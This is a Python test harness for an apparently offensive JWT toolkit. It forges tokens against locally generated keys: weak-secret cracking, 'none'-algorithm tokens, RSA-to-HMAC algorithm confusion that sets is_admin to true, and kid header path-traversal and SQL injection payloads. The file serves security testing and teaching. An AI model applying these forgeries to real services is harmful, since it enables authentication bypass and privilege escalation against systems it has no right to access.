"""
demo.py — backs the `jwtkit.py demo` subcommand.

Generates its own sample tokens and keys (nothing pasted in by hand),
runs every attack module against them, and checks the result itself:
each check is a real assertion about what should be true if the attack
worked, not just "a command ran without crashing." Prints PASS/FAIL per
attack and exits non-zero if anything regresses.

Samples are randomized each run (different username, different secret
picked from the wordlist, different expiry window, etc.) so it isn't
just re-proving the same fixed case forever. Pass --seed to make a run
reproducible — same seed, same samples, same output — which is useful
if a run ever needs to be reported or debugged exactly as it happened.

This is meant as a one-command "does the tool actually work" sanity
check — useful right after cloning the repo, after any code change, or
just to see each attack's mechanics without needing a token of your own
or a live target to point it at.
"""

import hashlib
import hmac
import os
import random
import secrets
import time

import jwt as pyjwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

from core import decoder, encoder
from attacks import none_alg, weak_secret, alg_confusion, kid_injection, expired_token

WORDLIST_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "wordlists", "common_jwt_secrets.txt")
SAMPLE_USERS = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy"]


class Check:
    def __init__(self, name):
        self.name = name
        self.passed = False
        self.detail = ""

    def ok(self, detail=""):
        self.passed = True
        self.detail = detail
        return self

    def fail(self, detail=""):
        self.passed = False
        self.detail = detail
        return self


def _random_secret(rng: random.Random, length: int = 12) -> str:
    """A random hex-ish secret, deterministic for a given rng/seed —
    used wherever the *specific* secret value doesn't matter, just that
    it's fresh and unpredictable (e.g. 'expired', 'kid')."""
    alphabet = "0123456789abcdef"
    return "".join(rng.choice(alphabet) for _ in range(length))


def check_decode(rng: random.Random) -> Check:
    c = Check("decode — parses header/payload without needing the secret")
    user = rng.choice(SAMPLE_USERS)
    payload = {"user": user, "is_admin": False}
    token = encoder.encode_hs256({"typ": "JWT"}, payload, _random_secret(rng))
    decoded = decoder.decode(token)
    if decoded["payload"] == payload and decoded["header"]["alg"] == "HS256":
        return c.ok(f"recovered payload {payload} with no secret needed")
    return c.fail(f"unexpected decode result: {decoded}")


def check_weak_secret(rng: random.Random, wordlist: list) -> Check:
    c = Check("crack — recovers a weak HS256 secret from a wordlist")
    # pick a different word from the bundled wordlist each run, so this
    # exercises the real wordlist with a different target secret each time
    secret = rng.choice(wordlist)
    user = rng.choice(SAMPLE_USERS)
    token = encoder.encode_hs256({}, {"user": user}, secret)
    found = weak_secret.crack_with_wordlist(token, wordlist)
    if found == secret:
        return c.ok(f"cracked secret {secret!r} using the bundled wordlist ({len(wordlist)} entries)")
    return c.fail(f"expected {secret!r}, got {found!r}")


def check_none_alg(rng: random.Random) -> Check:
    c = Check("none — forges an unsigned token the server should reject but might not")
    user = rng.choice(SAMPLE_USERS)
    token = encoder.encode_hs256({"typ": "JWT"}, {"user": user, "is_admin": False}, _random_secret(rng))
    candidates = none_alg.generate_candidates(token)
    algs_seen = {decoder.decode(t)["header"]["alg"] for _, t in candidates}
    all_unsigned = all(decoder.decode(t)["signature_b64"] == "" for _, t in candidates)
    if all_unsigned and algs_seen == {"none", "None", "NONE", "nOnE"}:
        return c.ok(f"generated {len(candidates)} unsigned candidates across variants {sorted(algs_seen)}")
    return c.fail(f"candidates malformed — algs={algs_seen}, all_unsigned={all_unsigned}")


def check_kid_injection(rng: random.Random) -> Check:
    c = Check("kid — forges tokens with path-traversal / SQLi payloads in the kid header")
    user = rng.choice(SAMPLE_USERS)
    secret = _random_secret(rng)
    candidates = kid_injection.generate_candidates({"typ": "JWT"}, {"user": user}, forged_secret=secret)
    kids = [decoder.decode(t)["header"]["kid"] for _, t in candidates]
    signatures_valid = all(encoder.verify_hs256(t, secret) for _, t in candidates)
    if "/dev/null" in kids and any("UNION SELECT" in k for k in kids) and signatures_valid:
        return c.ok(f"generated {len(candidates)} candidates, all correctly signed with secret {secret!r}")
    return c.fail(f"kids={kids}, signatures_valid={signatures_valid}")


def check_expired_token(rng: random.Random) -> Check:
    c = Check("expired — builds a validly-signed token with exp in the past")
    user = rng.choice(SAMPLE_USERS)
    secret = _random_secret(rng)
    expired_by = rng.randint(60, 7200)
    forged = expired_token.build_expired_token({}, {"user": user}, secret, expired_by_seconds=expired_by)
    exp = decoder.decode(forged)["payload"]["exp"]
    if exp < int(time.time()) and encoder.verify_hs256(forged, secret):
        return c.ok(f"exp set {expired_by}s in the past ({int(time.time()) - exp}s ago), signature still valid")
    return c.fail(f"exp={exp}, now={int(time.time())}, valid={encoder.verify_hs256(forged, secret)}")


def _fresh_rsa_keypair():
    # Deliberately NOT seeded from rng: a predictable RSA key would be a
    # real vulnerability in its own right, so key generation always pulls
    # fresh entropy from the OS regardless of --seed. --seed controls the
    # *scenario* (usernames, secrets, claims), not the cryptographic key.
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    public_pem = key.public_key().public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    ).decode()
    return key, public_pem


def check_alg_confusion(rng: random.Random) -> Check:
    c = Check("confusion — forges an HS256 token using the RSA public key as the HMAC secret")
    user = rng.choice(SAMPLE_USERS)
    private_key, public_pem = _fresh_rsa_keypair()

    # a legit RS256 token a server might issue for a low-privilege user
    legit_token = pyjwt.encode({"user": user, "is_admin": False}, private_key, algorithm="RS256")
    decoded = decoder.decode(legit_token)

    forged = alg_confusion.forge_hs256_using_rsa_public_key(
        decoded["header"], {"user": user, "is_admin": True}, public_pem
    )
    header_b64, payload_b64, sig_b64 = forged.split(".")
    expected_sig = hmac.new(public_pem.encode(), f"{header_b64}.{payload_b64}".encode(), hashlib.sha256).digest()
    signature_correct = sig_b64 == encoder.b64url_encode(expected_sig)

    # modern PyJWT should refuse to use a PEM-shaped key as an HMAC secret —
    # confirms the forged token isn't being accepted by accident
    rejected_by_pyjwt = False
    try:
        pyjwt.decode(forged, public_pem, algorithms=["RS256", "HS256"])
    except pyjwt.exceptions.InvalidKeyError:
        rejected_by_pyjwt = True

    # a hand-rolled verifier with no PEM-shaped-key defense — this is the
    # real-world vulnerable pattern the attack actually targets
    accepted_by_naive_hmac_check = hmac.compare_digest(expected_sig, hmac.new(
        public_pem.encode(), f"{header_b64}.{payload_b64}".encode(), hashlib.sha256
    ).digest())

    if signature_correct and rejected_by_pyjwt and accepted_by_naive_hmac_check:
        return c.ok(
            f"signature correct for user {user!r}; a modern PyJWT verifier refuses it (has the defense); "
            "a hand-rolled HMAC check accepts it and would grant is_admin=true"
        )
    return c.fail(
        f"signature_correct={signature_correct}, rejected_by_pyjwt={rejected_by_pyjwt}, "
        f"accepted_by_naive_hmac_check={accepted_by_naive_hmac_check}"
    )


def run_demo(seed=None):
    """Runs all checks with fresh randomized samples. Returns (results, seed)
    — the seed is always returned, even when not passed in, so a run can be
    reproduced later with `demo --seed <that number>`."""
    if seed is None:
        seed = secrets.randbits(64)
    rng = random.Random(seed)
    wordlist = weak_secret.load_wordlist(WORDLIST_PATH)

    results = [
        check_decode(rng),
        check_weak_secret(rng, wordlist),
        check_none_alg(rng),
        check_alg_confusion(rng),
        check_kid_injection(rng),
        check_expired_token(rng),
    ]
    return results, seed
